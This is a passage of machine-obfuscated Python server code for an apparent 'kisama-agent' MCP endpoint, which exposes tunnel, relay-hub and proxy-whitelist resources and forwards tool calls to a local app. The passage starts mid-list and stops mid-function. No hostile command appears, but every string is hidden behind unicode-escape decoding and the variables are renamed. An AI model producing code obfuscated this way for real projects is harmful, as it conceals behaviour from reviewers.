{codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u003a\\u002f\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u0073\\u0075\\u006d\\u006d\\u0061\\u0072\\u0079', 'unicode_escape'), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u002d\\u006c\\u006f\\u0067\\u002d\\u0073\\u0075\\u006d\\u006d\\u0061\\u0072\\u0079', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u4efb\\u52a1\\u65e5\\u5fd7\\u7edf\\u8ba1\\u6458\\u8981', 'unicode_escape'), codecs.decode('\\u006d\\u0069\\u006d\\u0065\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u005f\\u0074\\u006f\\u006f\\u006c', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0074\\u0061\\u0073\\u006b\\u005f\\u006c\\u006f\\u0067\\u005f\\u0073\\u0075\\u006d\\u006d\\u0061\\u0072\\u0079', 'unicode_escape')}, {codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u003a\\u002f\\u002f\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u4e34\\u65f6\\u96a7\\u9053\\u5217\\u8868', 'unicode_escape'), codecs.decode('\\u006d\\u0069\\u006d\\u0065\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u005f\\u0074\\u006f\\u006f\\u006c', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0061\\u0072\\u0067\\u006f\\u005f\\u006c\\u0069\\u0073\\u0074', 'unicode_escape')}, {codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u003a\\u002f\\u002f\\u0068\\u0075\\u0062', 'unicode_escape'), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0068\\u0075\\u0062\\u0020\\u4e2d\\u7ee7\\u72b6\\u6001', 'unicode_escape'), codecs.decode('\\u006d\\u0069\\u006d\\u0065\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u005f\\u0074\\u006f\\u006f\\u006c', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0068\\u0075\\u0062\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')}, {codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u003a\\u002f\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u53cd\\u4ee3\\u767d\\u540d\\u5355\\u914d\\u7f6e', 'unicode_escape'), codecs.decode('\\u006d\\u0069\\u006d\\u0065\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u005f\\u0074\\u006f\\u006f\\u006c', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0070\\u0072\\u006f\\u0078\\u0079\\u005f\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u005f\\u0067\\u0065\\u0074', 'unicode_escape')}]
_MCP_RESOURCE_MAP = {r[codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape')]: r for r in _MCP_RESOURCES}

def _mcp_validate_args(O0_var_2144, args):
    if not isinstance(args, dict):
        raise _McpInvalidParams(codecs.decode('\\u0061\\u0072\\u0067\\u0075\\u006d\\u0065\\u006e\\u0074\\u0073\\u0020\\u006d\\u0075\\u0073\\u0074\\u0020\\u0062\\u0065\\u0020\\u0061\\u006e\\u0020\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'))
    O0_var_2145 = O0_var_2144[codecs.decode('\\u0069\\u006e\\u0070\\u0075\\u0074\\u0053\\u0063\\u0068\\u0065\\u006d\\u0061', 'unicode_escape')].get(codecs.decode('\\u0070\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'), {})
    for O0_var_2146 in O0_var_2144[codecs.decode('\\u0069\\u006e\\u0070\\u0075\\u0074\\u0053\\u0063\\u0068\\u0065\\u006d\\u0061', 'unicode_escape')].get(codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064', 'unicode_escape'), []):
        if O0_var_2146 not in args or args[O0_var_2146] is None:
            raise _McpInvalidParams(codecs.decode('\\u004d\\u0069\\u0073\\u0073\\u0069\\u006e\\u0067\\u0020\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064\\u0020\\u0061\\u0072\\u0067\\u0075\\u006d\\u0065\\u006e\\u0074\\u003a\\u0020', 'unicode_escape') + str(O0_var_2146))
    for O0_var_2147, O0_var_2148 in args.items():
        if O0_var_2147 not in O0_var_2145 or O0_var_2148 is None:
            continue
        O0_var_2149 = O0_var_2145[O0_var_2147]
        O0_var_2150 = O0_var_2149.get(codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'))
        O0_var_2151 = True
        if O0_var_2150 == codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'):
            O0_var_2151 = isinstance(O0_var_2148, str)
        elif O0_var_2150 == codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'):
            O0_var_2151 = isinstance(O0_var_2148, bool)
        elif O0_var_2150 == codecs.decode('\\u0069\\u006e\\u0074\\u0065\\u0067\\u0065\\u0072', 'unicode_escape'):
            O0_var_2151 = isinstance(O0_var_2148, int) and (not isinstance(O0_var_2148, bool))
        elif O0_var_2150 == codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape'):
            O0_var_2151 = isinstance(O0_var_2148, (int, float)) and (not isinstance(O0_var_2148, bool))
        elif O0_var_2150 == codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'):
            O0_var_2151 = isinstance(O0_var_2148, list)
        elif O0_var_2150 == codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'):
            O0_var_2151 = isinstance(O0_var_2148, dict)
        if not O0_var_2151:
            raise _McpInvalidParams(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0074\\u0079\\u0070\\u0065\\u0020\\u0066\\u006f\\u0072\\u0020\\u0061\\u0072\\u0067\\u0075\\u006d\\u0065\\u006e\\u0074\\u003a\\u0020', 'unicode_escape') + str(O0_var_2147))
        if codecs.decode('\\u0065\\u006e\\u0075\\u006d', 'unicode_escape') in O0_var_2149 and O0_var_2148 not in O0_var_2149[codecs.decode('\\u0065\\u006e\\u0075\\u006d', 'unicode_escape')]:
            raise _McpInvalidParams(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0076\\u0061\\u006c\\u0075\\u0065\\u0020\\u0066\\u006f\\u0072\\u0020\\u0061\\u0072\\u0067\\u0075\\u006d\\u0065\\u006e\\u0074\\u003a\\u0020', 'unicode_escape') + str(O0_var_2147))

async def _mcp_internal_request(method, path, query=None, body=None):
    O0_var_2152 = b''
    O0_var_2153 = [(b'host', b'127.0.0.1'), (b'user-agent', b'kisama-mcp-internal')]
    if body is not None:
        O0_var_2152 = json.dumps(body, ensure_ascii=False).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
        O0_var_2153.append((b'content-type', b'application/json'))
        O0_var_2153.append((b'content-length', str(len(O0_var_2152)).encode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))))
    O0_var_2154 = urlencode({O0_var_2155: O0_var_2156 for O0_var_2155, O0_var_2156 in (query or {}).items() if O0_var_2156 is not None})
    O0_var_2157 = {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070', 'unicode_escape'), codecs.decode('\\u0061\\u0073\\u0067\\u0069', 'unicode_escape'): {codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0033\\u002e\\u0030', 'unicode_escape'), codecs.decode('\\u0073\\u0070\\u0065\\u0063\\u005f\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0032\\u002e\\u0033', 'unicode_escape')}, codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u005f\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0031\\u002e\\u0031', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape'): method.upper(), codecs.decode('\\u0073\\u0063\\u0068\\u0065\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070', 'unicode_escape'), codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): path, codecs.decode('\\u0072\\u0061\\u0077\\u005f\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): path.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')), codecs.decode('\\u0071\\u0075\\u0065\\u0072\\u0079\\u005f\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'): O0_var_2154.encode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape')), codecs.decode('\\u0072\\u006f\\u006f\\u0074\\u005f\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape'): O0_var_2153, codecs.decode('\\u0063\\u006c\\u0069\\u0065\\u006e\\u0074', 'unicode_escape'): (codecs.decode('\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031', 'unicode_escape'), 0), codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072', 'unicode_escape'): (codecs.decode('\\u0031\\u0032\\u0037\\u002e\\u0030\\u002e\\u0030\\u002e\\u0031', 'unicode_escape'), int(getattr(Config, codecs.decode('\\u0050\\u004f\\u0052\\u0054', 'unicode_escape'), 8000) or 8000)), codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0069\\u006e\\u0074\\u0065\\u0072\\u006e\\u0061\\u006c\\u005f\\u006d\\u0063\\u0070', 'unicode_escape'): True}
    O0_var_2158 = False

    async def O0_fn_106():
        nonlocal O0_var_2158
        if not O0_var_2158:
            O0_var_2158 = True
            return {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): O0_var_2152, codecs.decode('\\u006d\\u006f\\u0072\\u0065\\u005f\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): False}
        return {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): b'', codecs.decode('\\u006d\\u006f\\u0072\\u0065\\u005f\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): False}
    O0_var_2159 = 500
    O0_var_2160 = []
    O0_var_2161 = []

    async def O0_fn_107(message):
        nonlocal O0_var_2159, O0_var_2160
        if message[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')] == codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065\\u002e\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'):
            O0_var_2159 = message[codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')]
            O0_var_2160 = message.get(codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape')) or []
        elif message[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')] == codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065\\u002e\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'):
            O0_var_2161.append(message.get(codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'), b''))
    await app(O0_var_2157, O0_fn_106, O0_fn_107)
    O0_var_2162 = {O0_var_2163.decode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u002d\\u0031', 'unicode_escape')).lower(): O0_var_2164.decode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u002d\\u0031', 'unicode_escape')) for O0_var_2163, O0_var_2164 in O0_var_2160}
    return (O0_var_2159, O0_var_2162, b''.join(O0_var_2161))

async def _mcp_call_tool(name, args):
    O0_var_2165 = _MCP_TOOL_MAP.get(name)
    if O0_var_2165 is None:
        raise _McpInvalidParams(codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0074\\u006f\\u006f\\u006c\\u003a\\u0020', 'unicode_escape') + str(name))
    _mcp_validate_args(O0_var_2165, args)
    O0_var_2166 = O0_var_2165[codecs.decode('\\u0069\\u006e\\u0070\\u0075\\u0074\\u0053\\u0063\\u0068\\u0065\\u006d\\u0061', 'unicode_escape')].get(codecs.decode('\\u0070\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'), {})
    O0_var_2167 = O0_var_2165[codecs.decode('\\u005f\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')]
    for O0_var_2168 in re.findall(codecs.decode('\\u005c\\u007b\\u0028\\u005c\\u0077\\u002b\\u0029\\u005c\\u007d', 'unicode_escape'), O0_var_2167):
        O0_var_2167 = O0_var_2167.replace(codecs.decode('\\u007b', 'unicode_escape') + O0_var_2168 + codecs.decode('\\u007d', 'unicode_escape'), str(args[O0_var_2168]))
    O0_var_2169 = {}
    for O0_var_2170 in O0_var_2165[codecs.decode('\\u005f\\u0071\\u0075\\u0065\\u0072\\u0079\\u005f\\u0061\\u0072\\u0067\\u0073', 'unicode_escape')]:
        if O0_var_2170 in args and args[O0_var_2170] is not None:
            O0_var_2169[O0_var_2170] = args[O0_var_2170]
    O0_var_2171 = None
    O0_var_2172 = O0_var_2165[codecs.decode('\\u005f\\u0062\\u006f\\u0064\\u0079\\u005f\\u006d\\u006f\\u0064\\u0065', 'unicode_escape')]
    if O0_var_2172 == codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'):
        O0_var_2171 = {O0_var_2173: args[O0_var_2173] for O0_var_2173 in args if O0_var_2173 in O0_var_2166}
    elif O0_var_2172 == codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'):
        O0_var_2174 = O0_var_2165[codecs.decode('\\u005f\\u0062\\u006f\\u0064\\u0079\\u005f\\u0066\\u0069\\u0065\\u006c\\u0064', 'unicode_escape')]
        O0_var_2171 = args[O0_var_2174]
        O0_var_2175 = O0_var_2166[O0_var_2174].get(codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'))
        if O0_var_2175 == codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape') and (not isinstance(O0_var_2171, dict)):
            raise _McpInvalidParams(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0074\\u0079\\u0070\\u0065\\u0020\\u0066\\u006f\\u0072\\u0020\\u0061\\u0072\\u0067\\u0075\\u006d\\u0065\\u006e\\u0074\\u003a\\u0020', 'unicode_escape') + str(O0_var_2174))
        if O0_var_2175 == codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape') and (not isinstance(O0_var_2171, list)):
            raise _McpInvalidParams(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0074\\u0079\\u0070\\u0065\\u0020\\u0066\\u006f\\u0072\\u0020\\u0061\\u0072\\u0067\\u0075\\u006d\\u0065\\u006e\\u0074\\u003a\\u0020', 'unicode_escape') + str(O0_var_2174))
    O0_var_2176, O0_var_2177, O0_var_2178 = await _mcp_internal_request(O0_var_2165[codecs.decode('\\u005f\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape')], O0_var_2167, query=O0_var_2169, body=O0_var_2171)
    O0_var_2179 = O0_var_2177.get(codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape'))
    if codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape') in O0_var_2179:
        try:
            O0_var_2180 = json.loads(O0_var_2178.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))) if O0_var_2178 else {}
        except Exception:
            O0_var_2180 = {codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'): O0_var_2178.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), errors=codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'))}
    else:
        O0_var_2180 = {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape') if 200 <= O0_var_2176 < 300 else codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): O0_var_2176, codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u005f\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): O0_var_2179, codecs.decode('\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'): codecs.decode('\\u0062\\u0061\\u0073\\u0065\\u0036\\u0034', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074', 'unicode_escape'): base64.b64encode(O0_var_2178).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape')), codecs.decode('\\u0073\\u0069\\u007a\\u0065', 'unicode_escape'): len(O0_var_2178)}
    if name == codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape') and isinstance(O0_var_2180, dict):
        O0_var_2180.pop(codecs.decode('\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'), None)
        O0_var_2180.pop(codecs.decode('\\u006e\\u006f\\u0069\\u0073\\u0065\\u005f\\u006b\\u0065\\u0079', 'unicode_escape'), None)
    return (O0_var_2180, O0_var_2176 >= 400)

def _mcp_tool_result(data, O0_var_2181=False):
    O0_var_2182 = json.dumps(data, ensure_ascii=False, default=str)
    O0_var_2183 = False
    if len(O0_var_2182.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))) > MCP_MAX_OUTPUT_BYTES:
        O0_var_2182 = O0_var_2182.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))[:MCP_MAX_OUTPUT_BYTES].decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), errors=codecs.decode('\\u0069\\u0067\\u006e\\u006f\\u0072\\u0065', 'unicode_escape')) + codecs.decode('\\u000a\\u002e\\u002e\\u002e\\u005b\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064\\u005d', 'unicode_escape')
        O0_var_2183 = True
    O0_var_2184 = {codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074', 'unicode_escape'): [{codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0074\\u0065\\u0078\\u0074', 'unicode_escape'), codecs.decode('\\u0074\\u0065\\u0078\\u0074', 'unicode_escape'): O0_var_2182}], codecs.decode('\\u0069\\u0073\\u0045\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): bool(O0_var_2181)}
    if O0_var_2183:
        O0_var_2184[codecs.decode('\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064', 'unicode_escape')] = True
        O0_var_2184[codecs.decode('\\u0073\\u0074\\u0072\\u0075\\u0063\\u0074\\u0075\\u0072\\u0065\\u0064\\u0043\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074', 'unicode_escape')] = {codecs.decode('\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064', 'unicode_escape'): True}
    else:
        O0_var_2184[codecs.decode('\\u0073\\u0074\\u0072\\u0075\\u0063\\u0074\\u0075\\u0072\\u0065\\u0064\\u0043\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074', 'unicode_escape')] = data
    return O0_var_2184

def _mcp_error(O0_var_2185, code, message, O0_var_2186=200):
    return JSONResponse(status_code=O0_var_2186, content={codecs.decode('\\u006a\\u0073\\u006f\\u006e\\u0072\\u0070\\u0063', 'unicode_escape'): codecs.decode('\\u0032\\u002e\\u0030', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): O0_var_2185, codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): {codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): code, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): message}})

def _mcp_success(O0_var_2187, O0_var_2188, O0_var_2189=False):
    if O0_var_2189:
        O0_var_2188 = dict(O0_var_2188)
        O0_var_2188.setdefault(codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006d\\u0070\\u006c\\u0065\\u0074\\u0065', 'unicode_escape'))
    return JSONResponse(content={codecs.decode('\\u006a\\u0073\\u006f\\u006e\\u0072\\u0070\\u0063', 'unicode_escape'): codecs.decode('\\u0032\\u002e\\u0030', 'unicode_escape'), codecs.decode('\\u0069\\u0064', 'unicode_escape'): O0_var_2187, codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074', 'unicode_escape'): O0_var_2188})

def _mcp_server_capabilities():
    return {codecs.decode('\\u0074\\u006f\\u006f\\u006c\\u0073', 'unicode_escape'): {codecs.decode('\\u006c\\u0069\\u0073\\u0074\\u0043\\u0068\\u0061\\u006e\\u0067\\u0065\\u0064', 'unicode_escape'): False}, codecs.decode('\\u0072\\u0065\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u0073', 'unicode_escape'): {codecs.decode('\\u0073\\u0075\\u0062\\u0073\\u0063\\u0072\\u0069\\u0062\\u0065', 'unicode_escape'): False, codecs.decode('\\u006c\\u0069\\u0073\\u0074\\u0043\\u0068\\u0061\\u006e\\u0067\\u0065\\u0064', 'unicode_escape'): False}}

def _mcp_server_info():
    return {codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): Config.AGENT_VERSION}

def _mcp_public_tools():
    return [{O0_var_2191: O0_var_2192 for O0_var_2191, O0_var_2192 in O0_var_2190.items() if not O0_var_2191.startswith(codecs.decode('\\u005f', 'unicode_escape'))} for O0_var_2190 in _MCP_TOOLS]

def _mcp_public_resources():
    return [{O0_var_2194: O0_var_2195 for O0_var_2194, O0_var_2195 in O0_var_2193.items() if not O0_var_2194.startswith(codecs.decode('\\u005f', 'unicode_escape'))} for O0_var_2193 in _MCP_RESOURCES]

@app.post(codecs.decode('\\u002f\\u006d\\u0063\\u0070', 'unicode_escape'))
@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u006d\\u0063\\u0070', 'unicode_escape'))
async def O0_fn_108(request: Request):
    O0_var_2196 = await request.body()
    if len(O0_var_2196) > MCP_MAX_REQUEST_BYTES:
        return _mcp_error(None, -32600, codecs.decode('\\u0052\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0020\\u0062\\u006f\\u0064\\u0079\\u0020\\u0074\\u006f\\u006f\\u0020\\u006c\\u0061\\u0072\\u0067\\u0065', 'unicode_escape'), 413)
    try:
        O0_var_2197 = json.loads(O0_var_2196.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))) if O0_var_2196 else None
    except Exception:
        return _mcp_error(None, -32700, codecs.decode('\\u0050\\u0061\\u0072\\u0073\\u0065\\u0020\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), 400)
    if isinstance(O0_var_2197, list):
        return _mcp_error(None, -32600, codecs.decode('\\u0042\\u0061\\u0074\\u0063\\u0068\\u0020\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0073\\u0020\\u0061\\u0072\\u0065\\u0020\\u006e\\u006f\\u0074\\u0020\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064', 'unicode_escape'), 400)
    if not isinstance(O0_var_2197, dict):
        return _mcp_error(None, -32600, codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0052\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), 400)
    O0_var_2198 = codecs.decode('\\u0069\\u0064', 'unicode_escape') not in O0_var_2197
    O0_var_2199 = O0_var_2197.get(codecs.decode('\\u0069\\u0064', 'unicode_escape'))
    O0_var_2200 = O0_var_2197.get(codecs.decode('\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape'))
    if O0_var_2197.get(codecs.decode('\\u006a\\u0073\\u006f\\u006e\\u0072\\u0070\\u0063', 'unicode_escape')) != codecs.decode('\\u0032\\u002e\\u0030', 'unicode_escape') or not isinstance(O0_var_2200, str) or (not O0_var_2200):
        return _mcp_error(O0_var_2199, -32600, codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0052\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), 400)
    if O0_var_2198:
